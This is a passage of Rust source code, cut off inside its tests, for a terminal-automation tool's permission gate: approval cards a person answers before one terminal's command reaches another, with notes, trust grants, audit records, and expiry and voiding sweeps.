//! What the gates keep (exec-permission spec §4.4–§4.8): the cards a person is asked on, the notes put on a question,
//! where the trust and audit records are. The flow that uses them is in `commands::gated`.
//!
//! A card hangs on the terminal it is about: while it waits, every row of that terminal shows a question of `rapp`
//! in place of the program's status (`app=rapp`, `state=blocked`), with the whole command in `ask.text` and the rest
//! in `card`. A person answers it as any question, through `reply`, with the keys [`ALLOW`] or [`DENY`]; nothing of
//! that ever reaches the terminal. Where the target has a window of its own, the card is shown there too ([`window_of`])
//! and `n` typed at that window's own keyboard refuses it. A `y` there allows nothing (SF-261213-08): bytes on a tty
//! cannot say who sent them, and a program can type into a terminal app's window; allowing takes 「需要你」.

use crate::by::Caller;
use crate::gate::words::coded;
use crate::gate::{self as rules, headline, project_of, Headline, Verdict, Where, Who};
use crate::list::TermRow;
use crate::pty::ask::Ask;
use crate::pty::local::Status;
use crate::pty::ps::Ps;
use rapp_net::audit::{self, Line, Term};
use rapp_net::trust::Trust;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use crate::pty::window_card::{plain, width};
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;

/// The keys a person answers a card with: not keys, never sent anywhere.
pub const ALLOW: &str = "Rapp-Allow-Once";
pub const DENY: &str = "Rapp-Deny";
/// Whether `keys` answer a card: they never go to a terminal, card or not.
pub fn is_card_key(keys: &[String]) -> bool {
    matches!(keys, [k] if k == ALLOW || k == DENY)
}

/// The buttons of a card, as `ask.buttons` has them.
pub const BUTTONS: [&str; 2] = ["允许这一次", "拒绝"];
/// `--hold`: by default, and at most.
pub const HOLD: u64 = 100;
pub const HOLD_MAX: u64 = 600;
/// A card nobody answered goes after this long; what came of one is kept this long for the command to ask again.
pub const EXPIRE: u64 = 3600;
pub const KEEP: u64 = 600;
/// The longest note, in characters.
pub const NOTE_MAX: usize = 200;

/// What the commands are told.
pub mod code {
    /// A person did not let it through: said no, or the card went void or expired. Exit 6.
    pub const DENIED: &str = "denied";
    /// Only a person can do this. Exit 6.
    pub const ONLY_PERSON: &str = "only person";
    /// Still waiting for a person. Exit 7.
    pub const WAITING: &str = "waiting";
}

/// What came of a card.
#[derive(Clone, Debug, PartialEq)]
pub enum Outcome {
    /// Allowed, and sent.
    Allowed,
    Denied(Option<String>),
    Void,
    Expired,
}

impl Outcome {
    pub fn decision(&self) -> &'static str {
        match self {
            Outcome::Allowed => audit::decision::ALLOWED_ONCE,
            Outcome::Denied(_) => audit::decision::DENIED,
            Outcome::Void => audit::decision::VOID,
            Outcome::Expired => audit::decision::EXPIRED,
        }
    }
}

/// What a row shows of a card, beside its question.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct CardView {
    /// The terminal that asks, by name.
    pub by: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub kinds: Vec<String>,
    /// Which of the 4 always asked, and in words.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub never: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub never_label: Option<String>,
    /// What the terminal that asks said of why (`--note`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    /// The terminal that asks is the Host Agent terminal.
    #[serde(default, skip_serializing_if = "is_false")]
    pub host: bool,
    /// The question's text (`Ps.msg`) is a headline in plain words; an old serve's is not, and shows as it did.
    #[serde(default, skip_serializing_if = "is_false")]
    pub plain: bool,
    /// The command was not seen through: the card opens it.
    #[serde(default, skip_serializing_if = "is_false")]
    pub unknown: bool,
    /// What the allow button says, where not 「允许这一次」 (an [`AskOf`] card).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub allow: Option<String>,
    /// The terminal that asks is in an external round (external-risk card spec §6): it works on words from a terminal marked
    /// 外部风险, so what `trust.json` lets through is asked all the same. The apps say 「在处理外部的话」.
    #[serde(default, skip_serializing_if = "is_false")]
    pub external: bool,
    /// The words of the service's on this card as codes, for the apps to say in their language (i18n spec §2.3); the
    /// Chinese stays where it is. `head`: the question's text (`Ps.msg`), as `{"code", "args"}` or the parts of a
    /// headline (`gate_head`); `text_code`/`text_args`: `ask.text`, where the service wrote it; `by_code`: `by`, where
    /// no terminal asks; `note_code`: `note`, where the service wrote it; `allow_code`: `allow`; `never_label_code`:
    /// `never_label`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub head: Option<Value>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub text_code: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub text_args: Option<Value>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub by_code: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub note_code: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub allow_code: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub never_label_code: Option<String>,
}

fn is_false(b: &bool) -> bool {
    !*b
}

/// An opinion a terminal put on another's question (`--note` with `--answer`).
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Note {
    /// The terminal that said it, by name.
    pub by: String,
    pub text: String,
}

/// What a card of `ask` is about (rapp app commands spec): a command of the terminal it hangs on wants to use something
/// elsewhere, and a person lets it or not. Allowed, nothing is typed anywhere: the command is told yes, and does it.
#[derive(Clone, Debug, PartialEq)]
pub struct AskOf {
    /// What is let through (`app:<device id>/<app id>`).
    pub key: String,
    /// Allowed, `key` is let through for the Host from then on: only ever true for the Host Agent terminal's card.
    pub grant: bool,
    /// What the allow button says: [`ALLOW_USE`] for a grant, else [`ALLOW_SEND`].
    pub allow: String,
    /// A grant card allowed: whether its key was written down as let through (none before, or for no grant).
    pub granted: Option<bool>,
}

/// The allow buttons of an ask card: a grant's, and one that only sends. These very words are also what an `ask` request
/// says it wants (`allow`): never to change.
pub const ALLOW_USE: &str = "允许使用";
pub const ALLOW_SEND: &str = "允许发送";
/// Their codes, for the apps to say them in their language (`card.allow_code`, i18n spec §2.3).
pub const ALLOW_USE_CODE: &str = "gate_allow_use";
pub const ALLOW_SEND_CODE: &str = "gate_allow_send";

/// The code of an allow button's words (`AskOf::allow`): none for words that have none.
pub fn allow_code(allow: &str) -> Option<&'static str> {
    match allow {
        ALLOW_USE => Some(ALLOW_USE_CODE),
        ALLOW_SEND => Some(ALLOW_SEND_CODE),
        crate::serve::risk::ALLOW_OFF => Some(crate::serve::risk::ALLOW_OFF_CODE),
        crate::serve::adopt::ALLOW_ON => Some(crate::serve::adopt::ALLOW_ON_CODE),
        _ => None,
    }
}

/// Who asks on a card when it is no terminal of rApp's; the same as a code (`card.by_code`).
pub const NO_TERM: &str = "一个不在 rapp 终端里的程序";
pub const NO_TERM_CODE: &str = "gate_by_no_term";
/// Who asks on the card of a kept terminal opened again, and what it adds (kept-restart spec §6); their codes
/// (`card.by_code`, `card.note_code`).
pub const RESTARTER: &str = "自动重开";
pub const RESTARTER_CODE: &str = "gate_by_restart";
pub const RESTART_NOTE: &str = "常驻终端重开了，要接着跑原来的命令";
pub const RESTART_NOTE_CODE: &str = "gate_note_restart";
/// The same for a terminal handed to the Host (adopt-term spec §2.4).
pub const RESTART_NOTE_ADOPTED: &str = "交给 Host 的终端重开了，要接着跑原来的命令";
pub const RESTART_NOTE_ADOPTED_CODE: &str = "gate_note_restart_adopted";

/// The most bytes an `ask` takes: more is refused, never cut.
pub const ASK_MAX: usize = 8192;

/// A send that waits for a person.
#[derive(Clone, Debug)]
pub struct Card {
    /// What it is answered at.
    pub seq: u64,
    pub target: Term,
    pub caller: Option<Caller>,
    /// The caller is a terminal of this device: when it goes, so does the card.
    pub caller_here: bool,
    pub caller_name: String,
    /// The caller is the Host Agent terminal.
    pub caller_host: bool,
    pub text: String,
    pub enter: bool,
    pub keys: Vec<String>,
    pub verdict: Verdict,
    pub note: Option<String>,
    /// The target as it was: its state's number and its last input. Either changed, and it is void.
    pub st_seq: Option<u64>,
    pub input: u64,
    pub since: u64,
    /// For `open`: what was opened, so that the same `open` again finds it.
    pub open: Option<String>,
    pub result: Option<(Outcome, u64)>,
    /// Its result was told to a command.
    pub told: bool,
    /// The holder (its pid) of the target's window it was sent to; none while it was not.
    pub window: Option<u32>,
    /// The number its window shows it by, unique in this serve and above any an earlier one gave: given by
    /// [`Gate::put`]. Never `seq`, which two cards on two targets can share.
    pub wid: u64,
    /// What it says first, worked out once ([`Card::reword`]).
    pub head: Headline,
    /// A card of `ask`, on its caller's own terminal: none for a send or an open.
    pub ask: Option<AskOf>,
    /// Its caller is in an external round ([`CardView::external`]).
    pub external: bool,
    /// It holds what a kept terminal opened again ran (kept-restart spec §6): audited `via: restart`.
    pub restart: bool,
}

impl Card {
    pub fn view(&self) -> CardView {
        let (kinds, never) = match &self.verdict {
            Verdict::Kinds(k) => (k.clone(), None),
            Verdict::Literal { key, .. } => (vec![key.clone()], None),
            Verdict::Never(n) => (vec![], Some(*n)),
        };
        CardView {
            by: self.caller_name.clone(),
            cwd: self.target.cwd.clone(),
            kinds,
            never: never.map(|n| n.as_str().into()),
            never_label: never.map(|n| n.label().into()),
            note: self.note.clone(),
            host: self.caller_host,
            plain: true,
            unknown: self.head.unknown,
            allow: self.ask.as_ref().map(|a| a.allow.clone()),
            external: self.external,
            head: self.head.code.clone(),
            text_code: self.head.body.as_ref().and_then(|b| b["code"].as_str()).map(Into::into),
            text_args: self.head.body.as_ref().and_then(|b| b.get("args")).cloned(),
            // Only the service's own names are said by a code: a terminal's is its own.
            by_code: match self.caller_name.as_str() {
                NO_TERM if self.caller.is_none() => Some(NO_TERM_CODE.into()),
                RESTARTER if self.restart => Some(RESTARTER_CODE.into()),
                _ => None,
            },
            note_code: match self.note.as_deref() {
                Some(RESTART_NOTE) if self.restart => Some(RESTART_NOTE_CODE.into()),
                Some(RESTART_NOTE_ADOPTED) if self.restart => Some(RESTART_NOTE_ADOPTED_CODE.into()),
                _ => None,
            },
            allow_code: self.ask.as_ref().and_then(|a| allow_code(&a.allow)).map(Into::into),
            never_label_code: never.map(|n| n.label_code().into()),
        }
    }

    /// What the allow button says.
    fn allow_word(&self) -> &str {
        self.ask.as_ref().map_or(BUTTONS[0], |a| a.allow.as_str())
    }

    /// Works out what is asked, in a short line of plain words (`gate::words`): once, when the card is made, as it
    /// looks for the project on disk.
    pub fn reword(&mut self) {
        let name = plain(&self.caller_name);
        let project = project_of(self.target.cwd.as_deref().map(Path::new));
        let h = headline(&Who { name: &name, host: self.caller_host }, project.as_deref(), &self.whole_text(), &self.verdict);
        self.head = Headline { text: plain(&h.text), code: h.code.map(plain_all), ..h };
    }

    /// What is asked, in a short line of plain words.
    pub fn headline(&self) -> &str {
        &self.head.text
    }

    /// What it would send, keys and all.
    fn whole_text(&self) -> String {
        if self.keys.is_empty() { self.text.clone() } else { format!("{} {}", self.text, self.keys.join(" ")).trim().to_string() }
    }

    /// The line its target's window shows of it, `cols` wide, and whether it leaves the command out. The command is
    /// shown as it is, blanks and invisible characters aside ([`plain`]); where the line with the whole of it does not fit,
    /// it is left out. A command of more than one line (one line would hide that each runs) is never shown either. The
    /// window only ever refuses (n); allowing is in 「需要你」 on the phone or a computer (SF-261213-08).
    pub fn window_line(&self, cols: u16) -> (String, bool) {
        let head = self.headline();
        let text = self.whole_text();
        let deny = (format!("rApp：{head} —— 按 n 拒绝，到手机或电脑「需要你」里看全文再答"), true);
        if text.contains(['\n', '\r']) {
            return deny;
        }
        // Where to allow first, if it fits; else only that n refuses.
        for tail in [WINDOW_TAIL, "按 n 拒绝"] {
            let line = format!("rApp：{head} · {} —— {tail}", plain(&text));
            if width(&line) <= usize::from(cols) {
                return (line, false);
            }
        }
        // What to do first: a narrow window cuts the end.
        deny
    }

    /// The question the target shows while it waits.
    pub fn ps(&self) -> Ps {
        let msg = self.headline();
        let text = self.whole_text();
        Ps {
            state: "blocked".into(),
            kind: Some("permission".into()),
            app: Some("rapp".into()),
            msg: Some(msg.chars().take(crate::pty::ps::MSG_CHARS).collect()),
            progress: None,
            since: self.since,
            stopped: 0,
            seq: self.seq,
            asked: None,
            ask: Some(Ask {
                kind: "command".into(),
                text,
                options: vec![],
                whole: true,
                buttons: vec![self.allow_word().to_string(), BUTTONS[1].to_string()],
                of: None,
            }),
            children: vec![],
            children_more: 0,
        }
    }

    pub fn waiting(&self) -> bool {
        self.result.is_none()
    }

    /// The audit line of what came of it.
    pub fn line(&self, via: &str, outcome: &Outcome, device: Option<String>) -> Line {
        let (mut kind, never) = match &self.verdict {
            Verdict::Kinds(k) => (k.clone(), None),
            Verdict::Literal { key, .. } => (vec![key.clone()], None),
            Verdict::Never(n) => (vec![], Some(n.as_str().to_string())),
        };
        if let Some(a) = &self.ask {
            // What it was about, though it is always asked.
            kind = vec![a.key.clone()];
        }
        let who = match outcome {
            Outcome::Void | Outcome::Expired => audit::who::TERM,
            _ => audit::who::PERSON,
        };
        Line {
            ts: audit::now_ms(),
            via: via.into(),
            who: who.into(),
            device,
            caller: self.caller.as_ref().map(|c| Term { id: c.term.clone(), name: self.caller_name.clone(), cwd: None }),
            target: Some(self.target.clone()),
            kind,
            never,
            // An ask's words are in the record of the service that asked, and nowhere else.
            text: self.ask.is_none().then(|| self.text.clone()),
            whole: self.ask.is_none().then_some(true),
            note: self.note.clone(),
            decision: outcome.decision().into(),
            said: match outcome {
                Outcome::Denied(s) => s.clone(),
                _ => None,
            },
            ..Default::default()
        }
    }
}

/// `v` with every string in it [plain]: the blanks of a card's codes are shown as its words are.
pub fn plain_all(v: Value) -> Value {
    match v {
        Value::String(s) => Value::String(plain(&s)),
        Value::Array(a) => Value::Array(a.into_iter().map(plain_all).collect()),
        Value::Object(o) => Value::Object(o.into_iter().map(|(k, v)| (k, plain_all(v))).collect()),
        v => v,
    }
}

/// `{"code", "args"}` of a card's words, the blanks [plain] ([Headline::code], [Headline::body]).
pub fn card_words(code: &str, args: Value) -> Value {
    plain_all(coded(code, args))
}

/// What the line in a window adds when the whole of it fits.
/// How a window line with the command ends: the window refuses, 「需要你」 allows (SF-261213-08).
pub const WINDOW_TAIL: &str = "按 n 拒绝；要允许，到手机或电脑「需要你」里点";

/// The window `card` is shown in, of the terminals `live`: its target's own, when the target is there with a window (a
/// tty) whose keys may answer (`keys`: [`Status::answerable`] and the like); else none, not even the caller's. A target
/// missing from `live` (a busy scan) has none for now: the next sweep shows it.
pub fn window_of(card: &Card, live: &[Status], id_of: impl Fn(&Status) -> String, keys: impl Fn(&Status) -> bool) -> Option<String> {
    live.iter().any(|s| s.tty.is_some() && id_of(s) == card.target.id && keys(s)).then(|| card.target.id.clone())
}

/// The gates' memory, in serve.
pub struct Gate {
    /// By target id: one card a terminal, waiting, or with its result for a while.
    cards: Mutex<HashMap<String, Card>>,
    /// By target id: the notes on its question, and the question's `seq`.
    notes: Mutex<HashMap<String, (u64, Vec<Note>)>>,
    /// Woken when a card has a result.
    pub decided: tokio::sync::Notify,
    /// One gate decision at a time: what a target is like and what is done about it are one step.
    pub step: tokio::sync::Mutex<()>,
    /// One window op at a time: what a window is to show is read and sent as one step, so an older send never lands last.
    pub windows: tokio::sync::Mutex<()>,
    /// The next [`Card::wid`].
    next_wid: AtomicU64,
    /// The windows (by terminal id) sent a card and not sent none since.
    lit: Mutex<HashSet<String>>,
    /// By target id: the cards a person allowed whose text is on its way to the terminal ([`Gate::begin_send`]). The
    /// sending is itself input, so a sweep then must not take it for someone typing; nor may a second answer come in.
    sending: Mutex<HashSet<String>>,
    /// By [`Card::wid`]: the commands waiting on that card now, their askers still there ([`Gate::watch`]).
    waiters: Mutex<HashMap<u64, usize>>,
    root: Option<PathBuf>,
    home: PathBuf,
}

/// A command waiting on the card [`Card::wid`], while it is kept.
pub struct Watch<'a> {
    gate: &'a Gate,
    wid: u64,
}

impl Drop for Watch<'_> {
    fn drop(&mut self) {
        let mut all = lock(&self.gate.waiters);
        if let Some(n) = all.get_mut(&self.wid) {
            *n -= 1;
            if *n == 0 {
                all.remove(&self.wid);
            }
        }
    }
}

/// Now, in Unix seconds.
pub fn now() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs())
}

impl Gate {
    /// `root`: the data root (its `local/trust.json`, `local/audit/`); none: nothing is open and nothing is written.
    pub fn new(root: Option<PathBuf>) -> Gate {
        let home = rapp_net::config::user_home().unwrap_or_else(|| PathBuf::from("/"));
        Gate {
            cards: Default::default(),
            notes: Default::default(),
            decided: Default::default(),
            step: Default::default(),
            windows: Default::default(),
            // From the clock: a holder may still keep an answer to a number an earlier serve gave.
            next_wid: AtomicU64::new(audit::now_ms()),
            lit: Default::default(),
            sending: Default::default(),
            waiters: Default::default(),
            root,
            home,
        }
    }

    /// The data root, when there is one.
    pub fn root(&self) -> Option<&Path> {
        self.root.as_deref()
    }

    pub fn trust(&self) -> Trust {
        self.root.as_deref().map(|r| Trust::load(r).0).unwrap_or_default()
    }

    /// What `line` is, run in `cwd`.
    pub fn verdict_line(&self, line: &str, cwd: &Path) -> Verdict {
        let data_root = self.root.clone().unwrap_or_else(|| self.home.join("rapp"));
        rules::classify_line(line, &Where { cwd, home: &self.home, data_root: &data_root }, &rules::Disk)
    }

    /// What `line`, run in `cwd`, is, and whether it starts Claude Code in the crew's sandbox (SF-261213-31 ③,
    /// [`crate::gate::crew`]): then what it is, is what it is without its `--settings`.
    pub fn verdict_crew(&self, line: &str, cwd: &Path) -> (Verdict, bool) {
        let data_root = self.root.clone().unwrap_or_else(|| self.home.join("rapp"));
        if crate::gate::crew::sandboxed(line, cwd, &data_root, &self.home) {
            (self.verdict_line(&crate::gate::crew::judged(line), cwd), true)
        } else {
            (self.verdict_line(line, cwd), false)
        }
    }

    /// What the question `ps` of a terminal in `cwd` is.
    pub fn verdict_prompt(&self, ps: &Ps, cwd: &Path) -> Verdict {
        let data_root = self.root.clone().unwrap_or_else(|| self.home.join("rapp"));
        rules::classify_prompt(ps.msg.as_deref(), ps.ask.as_ref(), &Where { cwd, home: &self.home, data_root: &data_root }, &rules::Disk)
    }

    /// Adds `line` to the audit record; one that cannot be written is only a warning on stderr (serve's log).
    pub fn audit(&self, line: &Line) {
        let Some(root) = &self.root else { return };
        if let Err(e) = audit::append(root, line) {
            eprintln!("{{\"ev\":\"audit_failed\",\"err\":\"{}\"}}", e.kind());
        }
    }

    pub fn any_waiting(&self) -> bool {
        lock(&self.cards).values().any(Card::waiting)
    }

    pub fn card(&self, target: &str) -> Option<Card> {
        lock(&self.cards).get(target).cloned()
    }

    /// The card waiting on `target`.
    pub fn waiting(&self, target: &str) -> Option<Card> {
        self.card(target).filter(Card::waiting)
    }

    /// Takes the card `seq` waiting on `target` for sending what it holds, once: false when it is not waiting, is another,
    /// or is being sent already. Until it settles, no sweep voids it.
    pub fn begin_send(&self, target: &str, seq: u64) -> bool {
        let cards = lock(&self.cards);
        cards.get(target).is_some_and(|c| c.waiting() && c.seq == seq) && lock(&self.sending).insert(target.into())
    }

    /// Whether what the card on `target` holds is on its way to the terminal ([`Gate::begin_send`]).
    pub fn is_sending(&self, target: &str) -> bool {
        lock(&self.sending).contains(target)
    }

    /// The card a command run again means: the same terminal asked, for the same thing, on the same target (or `open`).
    pub fn same(&self, caller: Option<&Caller>, target: Option<&str>, text: Option<&str>, open: Option<&str>) -> Option<Card> {
        let now = now();
        lock(&self.cards)
            .values()
            .find(|c| {
                c.caller.as_ref() == caller
                    && c.ask.is_none()
                    && text.is_none_or(|t| c.text == t)
                    && c.open.as_deref() == open
                    && target.is_none_or(|t| c.target.id == t)
                    && !c.told
                    && c.result.as_ref().is_none_or(|(_, at)| now.saturating_sub(*at) < KEEP)
            })
            .cloned()
    }

    /// The `ask` card a command run again means: the same terminal asked to let the same key through for the same text.
    pub fn same_ask(&self, caller: &Caller, key: &str, text: &str, grant: bool) -> Option<Card> {
        let now = now();
        lock(&self.cards)
            .values()
            .find(|c| {
                c.caller.as_ref() == Some(caller)
                    && c.ask.as_ref().is_some_and(|a| a.key == key && a.grant == grant)
                    && c.text == text
                    && !c.told
                    && c.result.as_ref().is_none_or(|(_, at)| now.saturating_sub(*at) < KEEP)
            })
            .cloned()
    }

    /// Lets `key` through for the Host from now on, as a person did by allowing its card at `device`: into `trust.json`,
    /// with the audit's line of it. One that cannot be written is only a warning: the card was allowed all the same.
    /// Whether it is let through now.
    pub fn open_trust(&self, key: &str, device: &str) -> bool {
        let Some(root) = &self.root else { return false };
        let item = rapp_net::trust::Open { kind: key.into(), since: now(), device: device.into(), text: None };
        match rapp_net::trust::open(root, item) {
            Ok(true) => {
                self.audit(&Line {
                    ts: audit::now_ms(),
                    via: audit::via::TRUST.into(),
                    who: audit::who::PERSON.into(),
                    device: Some(device.into()).filter(|d: &String| !d.is_empty()),
                    kind: vec![key.into()],
                    decision: audit::decision::OPENED.into(),
                    ..Default::default()
                });
                true
            }
            Ok(false) => true,
            Err(e) => {
                let kind = e.root_cause().downcast_ref::<std::io::Error>().map_or_else(|| "other".to_string(), |e| format!("{:?}", e.kind()));
                eprintln!("{{\"ev\":\"trust_failed\",\"err\":\"{kind}\"}}");
                false
            }
        }
    }

    /// Notes on the card on `target` whether its grant was written down ([`AskOf::granted`]).
    pub fn set_granted(&self, target: &str, granted: bool) {
        if let Some(a) = lock(&self.cards).get_mut(target).and_then(|c| c.ask.as_mut()) {
            a.granted = Some(granted);
        }
    }

    /// Puts `card` on its target, in place of any there: the number it is known by ([`Card::wid`]).
    pub fn put(&self, mut card: Card) -> u64 {
        card.wid = self.next_wid.fetch_add(1, Ordering::Relaxed);
        let wid = card.wid;
        lock(&self.cards).insert(card.target.id.clone(), card);
        wid
    }

    /// Notes that a command waits on the card `wid` until what this gives back is dropped.
    pub fn watch(&self, wid: u64) -> Watch<'_> {
        *lock(&self.waiters).entry(wid).or_default() += 1;
        Watch { gate: self, wid }
    }

    /// Whether a command waits on the card `wid` now.
    pub fn watched(&self, wid: u64) -> bool {
        lock(&self.waiters).contains_key(&wid)
    }

    /// Notes the holder whose window the card on `target` was sent to.
    pub fn set_window(&self, target: &str, window: Option<u32>) {
        if let Some(c) = lock(&self.cards).get_mut(target) {
            c.window = window;
        }
    }

    /// The card the window of terminal `window` is to show: the one waiting on that terminal.
    pub fn shown_in(&self, window: &str) -> Option<Card> {
        shown_in(&lock(&self.cards), window).cloned()
    }

    /// Notes that the window of `id` was sent a card (`on`) or none.
    pub fn light(&self, id: &str, on: bool) {
        let mut lit = lock(&self.lit);
        match on {
            true => lit.insert(id.to_string()),
            false => lit.remove(id),
        };
    }

    /// Whether the window of `id` was sent a card, and not none since.
    pub fn lit(&self, id: &str) -> bool {
        lock(&self.lit).contains(id)
    }

    /// Whether some window was sent a card, and not none since: sweeps go on until each is sent none.
    pub fn any_lit(&self) -> bool {
        !lock(&self.lit).is_empty()
    }

    /// Forgets the windows that are not among `live` (a whole scan): their holders are gone.
    pub fn keep_lit(&self, live: impl Fn(&str) -> bool) {
        lock(&self.lit).retain(|id| live(id));
    }

    /// What was typed in the windows of `live` whose keys may answer (`keys`) to the card each shows, by its
    /// [`Card::wid`]: its target, that number, and the key of a person's reply it stands for ([`ALLOW`] or [`DENY`]). An
    /// answer to a card the window does not show (now) is none.
    pub fn window_answers(&self, live: &[Status], id_of: impl Fn(&Status) -> String, keys: impl Fn(&Status) -> bool) -> Vec<(String, u64, &'static str)> {
        let cards = lock(&self.cards);
        live.iter()
            .filter_map(|s| {
                // The answer first: `keys` may walk the process tree.
                let a = s.answer().filter(|_| keys(s))?;
                let c = shown_in(&cards, &id_of(s)).filter(|c| c.wid == a.seq)?;
                Some((c.target.id.clone(), c.wid, if a.allow { ALLOW } else { DENY }))
            })
            .collect()
    }

    /// Gives the card on `target` its result, once; false when it has one already.
    pub fn settle(&self, target: &str, outcome: Outcome) -> Option<Card> {
        let mut cards = lock(&self.cards);
        let c = cards.get_mut(target).filter(|c| c.waiting())?;
        c.result = Some((outcome, now()));
        lock(&self.sending).remove(target);
        let c = c.clone();
        drop(cards);
        self.decided.notify_waiters();
        Some(c)
    }

    /// Marks the result of the card on `target` as told to a command.
    pub fn told(&self, target: &str) {
        if let Some(c) = lock(&self.cards).get_mut(target) {
            c.told = true;
        }
    }

    /// Voids the waiting cards whose target changed or went, or whose caller went (a local one), and lets old ones go;
    /// `live` is every terminal that answered. `partial`: some did not answer in time (a busy machine), so one missing
    /// from `live` may well be there, and is not taken for gone. What was voided or expired, for the audit.
    pub fn sweep(&self, live: &[Status], partial: bool, id_of: impl Fn(&Status) -> String) -> Vec<(Card, Outcome)> {
        let now = now();
        let mut out = Vec::new();
        let mut cards = lock(&self.cards);
        cards.retain(|_, c| c.result.as_ref().is_none_or(|(_, at)| now.saturating_sub(*at) < KEEP));
        let sending = lock(&self.sending).clone();
        for c in cards.values_mut().filter(|c| c.waiting() && !sending.contains(&c.target.id)) {
            let target = live.iter().find(|s| id_of(s) == c.target.id);
            let changed = match target {
                None => !partial,
                // An ask card is about its caller's command, not about what that terminal shows or is typed.
                Some(_) if c.ask.is_some() => false,
                Some(s) => s.st().map(|s| s.seq) != c.st_seq || s.input != c.input,
            };
            let caller_gone = !partial && c.caller_here && c.caller.as_ref().is_some_and(|k| !live.iter().any(|s| id_of(s) == k.term));
            let outcome = if changed || caller_gone {
                Outcome::Void
            } else if now.saturating_sub(c.since) >= EXPIRE {
                Outcome::Expired
            } else {
                continue;
            };
            c.result = Some((outcome.clone(), now));
            out.push((c.clone(), outcome));
        }
        drop(cards);
        if !out.is_empty() {
            self.decided.notify_waiters();
        }
        out
    }

    /// Puts `note` by `by` on the question `seq` of `target`: one a terminal, the last one kept.
    pub fn note(&self, target: &str, seq: u64, by: &str, text: &str) {
        let mut notes = lock(&self.notes);
        let e = notes.entry(target.into()).or_insert((seq, vec![]));
        if e.0 != seq {
            *e = (seq, vec![]);
        }
        e.1.retain(|n| n.by != by);
        e.1.push(Note { by: by.into(), text: text.chars().take(NOTE_MAX).collect() });
    }

    /// The notes on the question `seq` of `target`; none once the question is another.
    pub fn notes(&self, target: &str, seq: Option<u64>) -> Vec<Note> {
        let mut notes = lock(&self.notes);
        match (notes.get(target), seq) {
            (Some((s, n)), Some(seq)) if *s == seq => n.clone(),
            (Some(_), _) => {
                notes.remove(target);
                vec![]
            }
            _ => vec![],
        }
    }

    /// The rows as they are to be shown: a terminal with a waiting card asks rapp's question, and the notes go with the
    /// question they are on.
    pub fn apply(&self, rows: &mut [TermRow]) {
        for r in rows {
            let seq = match self.waiting(&r.id) {
                Some(c) => {
                    r.ps = Some(c.ps());
                    r.card = Some(c.view());
                    r.unread = true;
                    Some(c.seq)
                }
                None => r.st.as_ref().map(|s| s.seq),
            };
            r.notes = self.notes(&r.id, seq);
        }
    }

    /// The same for one of `told`'s or `named`'s rows (JSON, with `id`).
    pub fn apply_json(&self, v: &mut serde_json::Value) {
        let Some(id) = v["id"].as_str().map(String::from) else { return };
        let seq = match self.waiting(&id) {
            Some(c) => {
                v["ps"] = serde_json::json!(c.ps());
                v["card"] = serde_json::json!(c.view());
                if v.get("st").is_some() {
                    v["st"] = serde_json::json!({"state": "blocked", "seq": c.seq});
                }
                Some(c.seq)
            }
            None => v["st"]["seq"].as_u64(),
        };
        let notes = self.notes(&id, seq);
        if !notes.is_empty() {
            v["notes"] = serde_json::json!(notes);
        }
    }
}

/// The card a window shows: only the one waiting on its own terminal.
fn shown_in<'a>(cards: &'a HashMap<String, Card>, window: &str) -> Option<&'a Card> {
    cards.get(window).filter(|c| c.waiting())
}

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn card(target: &str, caller: &str) -> Card {
        Card {
            seq: 1,
            target: Term { id: target.into(), name: "t".into(), cwd: None },
            caller: Some(Caller { dev: "1".into(), term: caller.into() }),
            caller_here: true,
            caller_name: "c".into(),
            caller_host: false,
            text: "ls".into(),
            enter: true,
            keys: vec![],
            verdict: Verdict::Kinds(vec!["ls".into()]),
            note: None,
            st_seq: Some(3),
            input: 0,
            since: now(),
            open: None,
            result: None,
            told: false,
            window: None,
            wid: 0,
            head: Headline::default(),
            ask: None,
            external: false,
            restart: false,
        }
    }

    fn ask_card(term: &str) -> Card {
        let ask = AskOf { key: "app:d/claude-desktop".into(), grant: false, allow: "允许发送".into(), granted: None };
        Card { target: Term { id: term.into(), name: "t".into(), cwd: None }, caller: Some(Caller { dev: "1".into(), term: term.into() }), ask: Some(ask), ..card(term, term) }
    }

    /// An ask card hangs on its caller's own terminal: what that terminal shows or is typed voids nothing; a whole scan
    /// without it does. It says what its button says.
    #[test]
    fn an_ask_card_goes_only_with_its_terminal() {
        let g = Gate::new(None);
        g.put(ask_card("term:pty:a"));
        let mut changed = st("term:pty:a", false, None);
        changed.input = 9;
        assert!(g.sweep(std::slice::from_ref(&changed), false, |s| s.name.clone()).is_empty());
        assert!(g.waiting("term:pty:a").is_some());
        let c = g.card("term:pty:a").unwrap();
        assert_eq!(c.view().allow.as_deref(), Some("允许发送"));
        assert_eq!(c.ps().ask.unwrap().buttons, ["允许发送", "拒绝"]);
        assert!(c.window_line(200).0.ends_with(&format!(" —— {WINDOW_TAIL}")), "{}", c.window_line(200).0);
        // A send's card is not what an ask run again means, nor the other way.
        let caller = Caller { dev: "1".into(), term: "term:pty:a".into() };
        assert!(g.same(Some(&caller), Some("term:pty:a"), Some("ls"), None).is_none());
        assert!(g.same_ask(&caller, "app:d/claude-desktop", "ls", false).is_some());
